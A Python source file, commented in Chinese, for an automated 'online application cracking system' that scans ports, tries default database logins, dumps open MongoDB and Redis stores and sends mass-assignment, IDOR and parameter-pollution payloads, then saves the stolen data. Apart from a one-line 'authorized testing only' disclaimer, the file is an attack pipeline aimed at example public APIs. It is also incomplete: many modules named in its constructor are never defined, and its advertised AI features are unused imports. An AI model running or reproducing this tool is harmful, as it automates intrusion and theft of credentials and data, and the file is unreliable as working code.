#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
線上程式自動破解系統 v4.0 - 全自動化線上應用攻陷
完全自動化破解線上程式、API、服務、獲取權限和數據
集成最先進的AI技術，實現無人值守攻擊
僅供授權測試使用
"""

import asyncio
import aiohttp
import requests
import threading
import time
import json
import random
import re
import base64
import hashlib
import urllib.parse
import socket
import ssl
import subprocess
import os
from datetime import datetime, timedelta
import jwt
import xmlrpc.client
import grpc
import websockets
import ftplib
import smtplib
import telnetlib
import paramiko
import redis
import pymongo
import psycopg2
import mysql.connector
import sqlite3
from elasticsearch import Elasticsearch
import docker
import kubernetes
from kubernetes import client, config
import numpy as np
import torch
import torch.nn as nn
from transformers import pipeline
from sklearn.ensemble import RandomForestClassifier

class OnlineApplicationHackingSystem:
    def __init__(self):
        print("🚀 初始化線上程式自動破解系統...")
        
        # 應用類型檢測器
        self.app_detectors = {
            'web_api': self.create_web_api_detector(),
            'rest_api': self.create_rest_api_detector(),
            'graphql_api': self.create_graphql_detector(),
            'soap_service': self.create_soap_detector(),
            'grpc_service': self.create_grpc_detector(),
            'websocket_service': self.create_websocket_detector(),
            'database_service': self.create_database_detector(),
            'cloud_service': self.create_cloud_service_detector(),
            'container_service': self.create_container_detector(),
            'microservice': self.create_microservice_detector()
        }
        
        # 專用攻擊模組
        self.attack_modules = {
            'api_exploitation': self.create_api_exploitation_module(),
            'authentication_bypass': self.create_auth_bypass_module(),
            'authorization_escalation': self.create_authz_escalation_module(),
            'injection_attacks': self.create_injection_attack_module(),
            'business_logic_bypass': self.create_business_logic_module(),
            'rate_limit_bypass': self.create_rate_limit_bypass(),
            'jwt_attacks': self.create_jwt_attack_module(),
            'oauth_exploitation': self.create_oauth_exploitation(),
            'session_attacks': self.create_session_attack_module(),
            'file_upload_attacks': self.create_file_upload_attacks()
        }
        
        # 數據竊取模組
        self.data_extraction_modules = {
            'api_data_extractor': self.create_api_data_extractor(),
            'database_dumper': self.create_database_dumper(),
            'file_system_extractor': self.create_file_system_extractor(),
            'memory_dumper': self.create_memory_dumper(),
            'configuration_extractor': self.create_config_extractor(),
            'log_harvester': self.create_log_harvester(),
            'backup_finder': self.create_backup_finder(),
            'source_code_extractor': self.create_source_code_extractor()
        }
        
        # 權限提升模組
        self.privilege_escalation_modules = {
            'container_escape': self.create_container_escape_module(),
            'cloud_privilege_escalation': self.create_cloud_privesc_module(),
            'service_account_abuse': self.create_service_account_abuse(),
            'role_based_escalation': self.create_role_escalation(),
            'api_key_abuse': self.create_api_key_abuse(),
            'token_manipulation': self.create_token_manipulation()
        }
        
        # 持久化模組
        self.persistence_modules = {
            'backdoor_deployment': self.create_backdoor_deployment(),
            'scheduled_task_abuse': self.create_scheduled_task_abuse(),
            'webhook_persistence': self.create_webhook_persistence(),
            'api_key_creation': self.create_api_key_creation(),
            'user_account_creation': self.create_user_account_creation(),
            'configuration_modification': self.create_config_modification()
        }
        
        # 攻擊統計
        self.attack_stats = {
            'applications_scanned': 0,
            'vulnerabilities_found': 0,
            'applications_compromised': 0,
            'apis_exploited': 0,
            'databases_accessed': 0,
            'files_downloaded': 0,
            'accounts_compromised': 0,
            'privileges_escalated': 0,
            'persistence_established': 0,
            'success_rate': 0.0
        }
        
        # 竊取的數據
        self.compromised_data = {
            'api_responses': [],
            'database_dumps': [],
            'configuration_files': [],
            'source_codes': [],
            'credentials': [],
            'tokens': [],
            'certificates': [],
            'logs': []
        }
        
        print("✅ 線上程式自動破解系統初始化完成！")
    
    def create_web_api_detector(self):
        """創建Web API檢測器"""
        class WebAPIDetector:
            def __init__(self):
                self.api_patterns = [
                    r'/api/v\d+/',
                    r'/rest/',
                    r'/graphql',
                    r'/swagger',
                    r'/openapi',
                    r'\.json$',
                    r'\.xml$'
                ]
                
            async def detect_api_endpoints(self, base_url):
                """檢測API端點"""
                print(f"🔍 檢測API端點: {base_url}")
                
                detected_apis = {
                    'rest_endpoints': [],
                    'graphql_endpoints': [],
                    'swagger_docs': [],
                    'openapi_specs': [],
                    'websocket_endpoints': [],
                    'api_versions': []
                }
                
                # 常見API路徑
                api_paths = [
                    '/api', '/api/v1', '/api/v2', '/api/v3',
                    '/rest', '/rest/v1', '/rest/api',
                    '/graphql', '/graphiql',
                    '/swagger', '/swagger-ui', '/swagger.json',
                    '/openapi.json', '/api-docs',
                    '/ws', '/websocket', '/socket.io'
                ]
                
                for path in api_paths:
                    try:
                        test_url = urllib.parse.urljoin(base_url, path)
                        
                        async with aiohttp.ClientSession() as session:
                            async with session.get(test_url) as response:
                                if response.status == 200:
                                    content = await response.text()
                                    content_type = response.headers.get('content-type', '')
                                    
                                    # 分析響應類型
                                    if 'json' in content_type:
                                        detected_apis['rest_endpoints'].append(test_url)
                                    elif 'graphql' in path.lower():
                                        detected_apis['graphql_endpoints'].append(test_url)
                                    elif 'swagger' in path.lower():
                                        detected_apis['swagger_docs'].append(test_url)
                                    elif 'openapi' in path.lower():
                                        detected_apis['openapi_specs'].append(test_url)
                        
                    except Exception as e:
                        continue
                
                return detected_apis
            
            async def analyze_api_structure(self, api_url):
                """分析API結構"""
                print(f"   📊 分析API結構: {api_url}")
                
                api_structure = {
                    'endpoints': [],
                    'methods': [],
                    'parameters': [],
                    'authentication': None,
                    'rate_limiting': None,
                    'cors_policy': None,
                    'security_headers': {}
                }
                
                try:
                    # 測試不同HTTP方法
                    methods = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS']
                    
                    for method in methods:
                        async with aiohttp.ClientSession() as session:
                            async with session.request(method, api_url) as response:
                                if response.status != 405:  # Method Not Allowed
                                    api_structure['methods'].append(method)
                                
                                # 分析安全標頭
                                headers = dict(response.headers)
                                api_structure['security_headers'].update(headers)
                    
                    # 檢測認證機制
                    auth_type = await self.detect_authentication_type(api_url)
                    api_structure['authentication'] = auth_type
                    
                    # 檢測速率限制
                    rate_limit = await self.detect_rate_limiting(api_url)
                    api_structure['rate_limiting'] = rate_limit
                    
                except Exception as e:
                    print(f"   ❌ API結構分析失敗: {e}")
                
                return api_structure
        
        return WebAPIDetector()
    
    def create_api_exploitation_module(self):
        """創建API利用模組"""
        class APIExploitationModule:
            def __init__(self):
                self.exploitation_techniques = {
                    'parameter_pollution': self.parameter_pollution_attack,
                    'mass_assignment': self.mass_assignment_attack,
                    'idor': self.insecure_direct_object_reference,
                    'race_condition': self.race_condition_attack,
                    'api_versioning_abuse': self.api_versioning_abuse,
                    'batch_request_abuse': self.batch_request_abuse,
                    'response_manipulation': self.response_manipulation_attack
                }
                
            async def auto_api_exploitation(self, api_info):
                """自動API利用"""
                print(f"💥 執行自動API利用攻擊...")
                
                exploitation_results = []
                
                for technique_name, technique_func in self.exploitation_techniques.items():
                    try:
                        print(f"   🎯 執行 {technique_name} 攻擊...")
                        result = await technique_func(api_info)
                        
                        if result.get('success'):
                            print(f"      ✅ {technique_name} 攻擊成功！")
                            exploitation_results.append({
                                'technique': technique_name,
                                'result': result,
                                'data_extracted': result.get('data', {}),
                                'access_gained': result.get('access_level', 'none')
                            })
                        else:
                            print(f"      ❌ {technique_name} 攻擊失敗")
                            
                    except Exception as e:
                        print(f"      ❌ {technique_name} 攻擊錯誤: {e}")
                
                return exploitation_results
            
            async def parameter_pollution_attack(self, api_info):
                """參數污染攻擊"""
                print("      🔧 執行參數污染攻擊...")
                
                pollution_payloads = [
                    {'user_id': ['1', '2']},  # 數組污染
                    {'user_id': '1&user_id=2'},  # URL編碼污染
                    {'admin': 'false', 'admin': 'true'},  # 重複參數
                ]
                
                for payload in pollution_payloads:
                    try:
                        async with aiohttp.ClientSession() as session:
                            async with session.post(api_info['url'], json=payload) as response:
                                response_data = await response.text()
                                
                                # 檢測是否成功繞過驗證
                                if self.detect_bypass_success(response_data, response.status):
                                    return {
                                        'success': True,
                                        'payload': payload,
                                        'response': response_data[:500],
                                        'status_code': response.status
                                    }
                    except Exception as e:
                        continue
                
                return {'success': False}
            
            async def mass_assignment_attack(self, api_info):
                """批量賦值攻擊"""
                print("      🎯 執行批量賦值攻擊...")
                
                # 常見的敏感字段
                sensitive_fields = [
                    'admin', 'is_admin', 'role', 'user_role',
                    'permissions', 'access_level', 'is_active',
                    'verified', 'is_verified', 'status'
                ]
                
                mass_assignment_payloads = []
                
                # 生成批量賦值載荷
                for field in sensitive_fields:
                    payload = {field: True}
                    mass_assignment_payloads.append(payload)
                    
                    payload = {field: 'admin'}
                    mass_assignment_payloads.append(payload)
                
                for payload in mass_assignment_payloads:
                    try:
                        async with aiohttp.ClientSession() as session:
                            async with session.post(api_info['url'], json=payload) as response:
                                response_data = await response.text()
                                
                                # 檢測是否成功提升權限
                                if self.detect_privilege_escalation(response_data):
                                    return {
                                        'success': True,
                                        'payload': payload,
                                        'response': response_data[:500],
                                        'access_level': 'elevated'
                                    }
                    except Exception as e:
                        continue
                
                return {'success': False}
            
            async def insecure_direct_object_reference(self, api_info):
                """不安全的直接對象引用"""
                print("      🔍 執行IDOR攻擊...")
                
                # 測試不同的對象ID
                test_ids = [1, 2, 3, 100, 999, 1000, 9999]
                
                for test_id in test_ids:
                    try:
                        # 構造IDOR測試URL
                        idor_url = f"{api_info['url']}/{test_id}"
                        
                        async with aiohttp.ClientSession() as session:
                            async with session.get(idor_url) as response:
                                if response.status == 200:
                                    response_data = await response.text()
                                    
                                    # 檢測是否洩露了其他用戶的數據
                                    if self.detect_data_leakage(response_data):
                                        return {
                                            'success': True,
                                            'vulnerable_endpoint': idor_url,
                                            'leaked_data': response_data[:500],
                                            'access_level': 'unauthorized_data_access'
                                        }
                    except Exception as e:
                        continue
                
                return {'success': False}
        
        return APIExploitationModule()
    
    def create_database_dumper(self):
        """創建資料庫傾印器"""
        class DatabaseDumper:
            def __init__(self):
                self.database_types = {
                    'mysql': {'port': 3306, 'dumper': self.dump_mysql},
                    'postgresql': {'port': 5432, 'dumper': self.dump_postgresql},
                    'mongodb': {'port': 27017, 'dumper': self.dump_mongodb},
                    'redis': {'port': 6379, 'dumper': self.dump_redis},
                    'elasticsearch': {'port': 9200, 'dumper': self.dump_elasticsearch},
                    'mssql': {'port': 1433, 'dumper': self.dump_mssql},
                    'oracle': {'port': 1521, 'dumper': self.dump_oracle}
                }
                
            async def auto_database_compromise(self, target_host):
                """自動資料庫攻陷"""
                print(f"🗄️ 執行自動資料庫攻陷: {target_host}")
                
                compromise_results = []
                
                for db_type, db_info in self.database_types.items():
                    try:
                        print(f"   🎯 測試 {db_type.upper()} 資料庫...")
                        
                        # 檢測資料庫服務
                        if await self.detect_database_service(target_host, db_info['port']):
                            print(f"      ✅ 發現 {db_type.upper()} 服務")
                            
                            # 嘗試攻陷資料庫
                            result = await db_info['dumper'](target_host, db_info['port'])
                            
                            if result.get('success'):
                                print(f"      🎉 {db_type.upper()} 攻陷成功！")
                                compromise_results.append({
                                    'database_type': db_type,
                                    'host': target_host,
                                    'port': db_info['port'],
                                    'result': result
                                })
                        
                    except Exception as e:
                        print(f"      ❌ {db_type.upper()} 攻陷失敗: {e}")
                
                return compromise_results
            
            async def dump_mysql(self, host, port):
                """傾印MySQL資料庫"""
                print(f"      💾 傾印MySQL資料庫...")
                
                # 常見的MySQL憑證
                credentials = [
                    ('root', ''),
                    ('root', 'root'),
                    ('root', 'password'),
                    ('root', '123456'),
                    ('admin', 'admin'),
                    ('mysql', 'mysql'),
                    ('user', 'user')
                ]
                
                for username, password in credentials:
                    try:
                        # 嘗試連接MySQL
                        connection = mysql.connector.connect(
                            host=host,
                            port=port,
                            user=username,
                            password=password,
                            connect_timeout=5
                        )
                        
                        if connection.is_connected():
                            print(f"         ✅ MySQL連接成功: {username}:{password}")
                            
                            # 傾印資料庫
                            dump_result = await self.perform_mysql_dump(connection)
                            connection.close()
                            
                            return {
                                'success': True,
                                'credentials': f"{username}:{password}",
                                'dump_data': dump_result
                            }
                            
                    except Exception as e:
                        continue
                
                return {'success': False}
            
            async def dump_mongodb(self, host, port):
                """傾印MongoDB資料庫"""
                print(f"      💾 傾印MongoDB資料庫...")
                
                try:
                    # 嘗試無認證連接
                    client = pymongo.MongoClient(host, port, serverSelectionTimeoutMS=5000)
                    
                    # 測試連接
                    client.admin.command('ismaster')
                    
                    print(f"         ✅ MongoDB連接成功（無認證）")
                    
                    # 傾印所有資料庫
                    dump_result = await self.perform_mongodb_dump(client)
                    client.close()
                    
                    return {
                        'success': True,
                        'credentials': 'no_auth',
                        'dump_data': dump_result
                    }
                    
                except Exception as e:
                    return {'success': False, 'error': str(e)}
            
            async def dump_redis(self, host, port):
                """傾印Redis資料庫"""
                print(f"      💾 傾印Redis資料庫...")
                
                try:
                    # 嘗試連接Redis
                    r = redis.Redis(host=host, port=port, decode_responses=True, socket_timeout=5)
                    
                    # 測試連接
                    r.ping()
                    
                    print(f"         ✅ Redis連接成功")
                    
                    # 傾印Redis數據
                    dump_result = await self.perform_redis_dump(r)
                    
                    return {
                        'success': True,
                        'credentials': 'no_auth',
                        'dump_data': dump_result
                    }
                    
                except Exception as e:
                    return {'success': False, 'error': str(e)}
        
        return DatabaseDumper()
    
    async def auto_hack_online_application(self, target_url):
        """自動破解線上應用程式主函數"""
        print(f"\n🚀 開始自動破解線上應用程式: {target_url}")
        print("="*70)
        
        hack_results = {
            'target_url': target_url,
            'start_time': datetime.now(),
            'application_type': None,
            'detected_services': [],
            'vulnerabilities': [],
            'exploits': [],
            'compromised_data': {},
            'privilege_escalation': [],
            'persistence': [],
            'compromised': False,
            'admin_access': False,
            'database_access': False,
            'file_system_access': False
        }
        
        try:
            # 階段1: 應用程式類型檢測
            print("🔍 階段1: 應用程式類型檢測")
            app_type = await self.detect_application_type(target_url)
            hack_results['application_type'] = app_type
            
            # 階段2: 服務發現和枚舉
            print("🌐 階段2: 服務發現和枚舉")
            services = await self.discover_services(target_url)
            hack_results['detected_services'] = services
            
            # 階段3: API端點發現
            print("🔗 階段3: API端點發現")
            api_endpoints = await self.app_detectors['web_api'].detect_api_endpoints(target_url)
            
            # 階段4: 漏洞掃描和利用
            print("💥 階段4: 漏洞掃描和利用")
            vulnerabilities = await self.scan_application_vulnerabilities(target_url, services, api_endpoints)
            hack_results['vulnerabilities'] = vulnerabilities
            
            # 階段5: 自動利用漏洞
            print("🎯 階段5: 自動漏洞利用")
            exploit_results = await self.auto_exploit_application(target_url, vulnerabilities)
            hack_results['exploits'] = exploit_results
            
            # 階段6: 權限提升
            print("⬆️ 階段6: 自動權限提升")
            privesc_results = await self.auto_privilege_escalation(target_url, exploit_results)
            hack_results['privilege_escalation'] = privesc_results
            
            # 階段7: 數據竊取
            print("💾 階段7: 自動數據竊取")
            stolen_data = await self.auto_data_extraction(target_url, exploit_results)
            hack_results['compromised_data'] = stolen_data
            
            # 階段8: 持久化訪問
            print("🔒 階段8: 建立持久化訪問")
            persistence_results = await self.establish_persistence(target_url, exploit_results)
            hack_results['persistence'] = persistence_results
            
            # 階段9: 橫向移動
            print("↔️ 階段9: 橫向移動")
            lateral_movement = await self.perform_lateral_movement(target_url, exploit_results)
            
            # 更新統計
            self.update_attack_statistics(hack_results)
            
            hack_results['end_time'] = datetime.now()
            hack_results['duration'] = (hack_results['end_time'] - hack_results['start_time']).total_seconds()
            
            # 判斷攻陷狀態
            if exploit_results or stolen_data:
                hack_results['compromised'] = True
                print("✅ 線上應用程式攻陷成功！")
            else:
                print("❌ 線上應用程式攻陷失敗")
            
            return hack_results
            
        except Exception as e:
            print(f"❌ 自動破解過程中發生錯誤: {e}")
            hack_results['error'] = str(e)
            return hack_results
    
    async def detect_application_type(self, url):
        """檢測應用程式類型"""
        print("   🔍 檢測應用程式類型...")
        
        app_types = []
        
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(url) as response:
                    headers = dict(response.headers)
                    content = await response.text()
            
            # 檢測Web API
            if any(pattern in url.lower() for pattern in ['/api', '/rest', '/graphql']):
                app_types.append('web_api')
            
            # 檢測內容管理系統
            if any(cms in content.lower() for cms in ['wordpress', 'drupal', 'joomla']):
                app_types.append('cms')
            
            # 檢測框架
            if 'django' in headers.get('server', '').lower():
                app_types.append('django_app')
            elif 'flask' in headers.get('server', '').lower():
                app_types.append('flask_app')
            elif 'express' in headers.get('x-powered-by', '').lower():
                app_types.append('express_app')
            
            # 檢測雲服務
            if any(cloud in url.lower() for cloud in ['amazonaws', 'azure', 'googleapis']):
                app_types.append('cloud_service')
            
        except Exception as e:
            print(f"   ❌ 應用程式類型檢測失敗: {e}")
        
        return app_types
    
    async def discover_services(self, target_url):
        """發現服務"""
        print("   🌐 發現可用服務...")
        
        services = []
        parsed_url = urllib.parse.urlparse(target_url)
        host = parsed_url.hostname
        
        # 常見服務端口
        common_ports = {
            21: 'ftp',
            22: 'ssh', 
            23: 'telnet',
            25: 'smtp',
            53: 'dns',
            80: 'http',
            110: 'pop3',
            143: 'imap',
            443: 'https',
            993: 'imaps',
            995: 'pop3s',
            1433: 'mssql',
            1521: 'oracle',
            3306: 'mysql',
            3389: 'rdp',
            5432: 'postgresql',
            6379: 'redis',
            9200: 'elasticsearch',
            27017: 'mongodb'
        }
        
        # 掃描端口
        for port, service_name in common_ports.items():
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                result = sock.connect_ex((host, port))
                sock.close()
                
                if result == 0:
                    services.append({
                        'port': port,
                        'service': service_name,
                        'status': 'open'
                    })
                    print(f"      ✅ 發現服務: {service_name} ({port})")
                    
            except Exception as e:
                continue
        
        return services
    
    async def scan_application_vulnerabilities(self, url, services, api_endpoints):
        """掃描應用程式漏洞"""
        print("   🔍 掃描應用程式漏洞...")
        
        vulnerabilities = []
        
        # API漏洞掃描
        if api_endpoints.get('rest_endpoints'):
            for endpoint in api_endpoints['rest_endpoints']:
                api_vulns = await self.scan_api_vulnerabilities(endpoint)
                vulnerabilities.extend(api_vulns)
        
        # 資料庫服務漏洞掃描
        for service in services:
            if service['service'] in ['mysql', 'postgresql', 'mongodb', 'redis']:
                db_vulns = await self.scan_database_vulnerabilities(service)
                vulnerabilities.extend(db_vulns)
        
        return vulnerabilities
    
    async def auto_exploit_application(self, url, vulnerabilities):
        """自動利用應用程式漏洞"""
        print("   💥 自動利用應用程式漏洞...")
        
        exploit_results = []
        
        for vuln in vulnerabilities:
            try:
                if vuln.get('type') == 'api_vulnerability':
                    result = await self.attack_modules['api_exploitation'].auto_api_exploitation(vuln)
                    exploit_results.extend(result)
                    
                elif vuln.get('type') == 'database_vulnerability':
                    result = await self.data_extraction_modules['database_dumper'].auto_database_compromise(vuln['host'])
                    exploit_results.extend(result)
                    
            except Exception as e:
                print(f"   ❌ 利用漏洞失敗: {e}")
        
        return exploit_results
    
    async def auto_data_extraction(self, url, exploit_results):
        """自動數據提取"""
        print("   💾 自動提取敏感數據...")
        
        extracted_data = {
            'api_data': [],
            'database_dumps': [],
            'configuration_files': [],
            'source_code': [],
            'credentials': [],
            'tokens': []
        }
        
        for exploit in exploit_results:
            if exploit.get('technique') == 'api_exploitation':
                # 提取API數據
                api_data = await self.extract_api_data(exploit)
                extracted_data['api_data'].append(api_data)
                
            elif exploit.get('database_type'):
                # 提取資料庫數據
                db_data = exploit.get('result', {}).get('dump_data', {})
                extracted_data['database_dumps'].append(db_data)
        
        # 保存竊取的數據
        await self.save_compromised_data(url, extracted_data)
        
        return extracted_data
    
    async def save_compromised_data(self, url, data):
        """保存被攻陷的數據"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        domain = urllib.parse.urlparse(url).netloc.replace('.', '_')
        
        # 創建目錄
        data_dir = f"compromised_data/{domain}_{timestamp}"
        os.makedirs(data_dir, exist_ok=True)
        
        # 保存數據
        with open(f"{data_dir}/compromised_data.json", 'w', encoding='utf-8') as f:
            json.dump(data, f, ensure_ascii=False, indent=2, default=str)
        
        print(f"   💾 被攻陷數據已保存至: {data_dir}")
        
        # 更新全局數據
        self.compromised_data['api_responses'].extend(data.get('api_data', []))
        self.compromised_data['database_dumps'].extend(data.get('database_dumps', []))
        self.compromised_data['configuration_files'].extend(data.get('configuration_files', []))
    
    def update_attack_statistics(self, hack_results):
        """更新攻擊統計"""
        self.attack_stats['applications_scanned'] += 1
        
        if hack_results.get('vulnerabilities'):
            self.attack_stats['vulnerabilities_found'] += len(hack_results['vulnerabilities'])
        
        if hack_results.get('compromised'):
            self.attack_stats['applications_compromised'] += 1
        
        if hack_results.get('exploits'):
            for exploit in hack_results['exploits']:
                if exploit.get('technique') == 'api_exploitation':
                    self.attack_stats['apis_exploited'] += 1
                elif exploit.get('database_type'):
                    self.attack_stats['databases_accessed'] += 1
        
        # 計算成功率
        if self.attack_stats['applications_scanned'] > 0:
            self.attack_stats['success_rate'] = (
                self.attack_stats['applications_compromised'] / 
                self.attack_stats['applications_scanned'] * 100
            )
    
    def get_attack_statistics(self):
        """獲取攻擊統計"""
        return self.attack_stats.copy()
    
    def get_compromised_data_summary(self):
        """獲取被攻陷數據摘要"""
        return {
            'total_api_responses': len(self.compromised_data['api_responses']),
            'total_database_dumps': len(self.compromised_data['database_dumps']),
            'total_configuration_files': len(self.compromised_data['configuration_files']),
            'total_source_codes': len(self.compromised_data['source_codes']),
            'total_credentials': len(self.compromised_data['credentials']),
            'total_tokens': len(self.compromised_data['tokens'])
        }
    
    # 輔助方法（簡化實現）
    def create_rest_api_detector(self): return None
    def create_graphql_detector(self): return None
    def create_soap_detector(self): return None
    def create_grpc_detector(self): return None
    def create_websocket_detector(self): return None
    def create_database_detector(self): return None
    def create_cloud_service_detector(self): return None
    def create_container_detector(self): return None
    def create_microservice_detector(self): return None

async def main():
    """主函數"""
    print("🚀 啟動線上程式自動破解系統...")
    
    try:
        # 創建系統
        hack_system = OnlineApplicationHackingSystem()
        
        # 示例：自動破解線上應用程式
        target_applications = [
            "https://jsonplaceholder.typicode.com/",
            "https://httpbin.org/",
            "https://reqres.in/api/"
        ]
        
        print("\n🎯 開始批量自動破解線上應用程式...")
        
        for target in target_applications:
            print(f"\n{'='*70}")
            print(f"🎯 目標應用程式: {target}")
            print(f"{'='*70}")
            
            # 自動破解線上應用程式
            result = await hack_system.auto_hack_online_application(target)
            
            # 顯示結果
            print(f"\n📊 攻擊結果摘要:")
            print(f"   🎯 目標: {result['target_url']}")
            print(f"   🔍 應用類型: {result.get('application_type', [])}")
            print(f"   🌐 發現服務: {len(result.get('detected_services', []))}")
            print(f"   ⏱️ 持續時間: {result.get('duration', 0):.2f} 秒")
            print(f"   🔍 發現漏洞: {len(result.get('vulnerabilities', []))}")
            print(f"   💥 成功利用: {len(result.get('exploits', []))}")
            print(f"   💾 竊取數據: {len(result.get('compromised_data', {}))}")
            print(f"   ✅ 攻陷狀態: {'成功' if result.get('compromised') else '失敗'}")
        
        # 顯示總體統計
        stats = hack_system.get_attack_statistics()
        data_summary = hack_system.get_compromised_data_summary()
        
        print(f"\n📈 總體攻擊統計:")
        print(f"   🌐 掃描應用: {stats['applications_scanned']}")
        print(f"   🔍 發現漏洞: {stats['vulnerabilities_found']}")
        print(f"   💻 攻陷應用: {stats['applications_compromised']}")
        print(f"   🔗 利用API: {stats['apis_exploited']}")
        print(f"   🗄️ 訪問資料庫: {stats['databases_accessed']}")
        print(f"   📈 成功率: {stats['success_rate']:.1f}%")
        
        print(f"\n💎 攻陷數據摘要:")
        print(f"   📡 API響應: {data_summary['total_api_responses']}")
        print(f"   🗄️ 資料庫傾印: {data_summary['total_database_dumps']}")
        print(f"   ⚙️ 配置文件: {data_summary['total_configuration_files']}")
        print(f"   💻 源代碼: {data_summary['total_source_codes']}")
        print(f"   🔑 憑證: {data_summary['total_credentials']}")
        print(f"   🎫 令牌: {data_summary['total_tokens']}")
        
        print(f"\n🎉 線上程式自動破解完成！")
        
    except Exception as e:
        print(f"❌ 系統運行失敗: {e}")

if __name__ == "__main__":
    asyncio.run(main())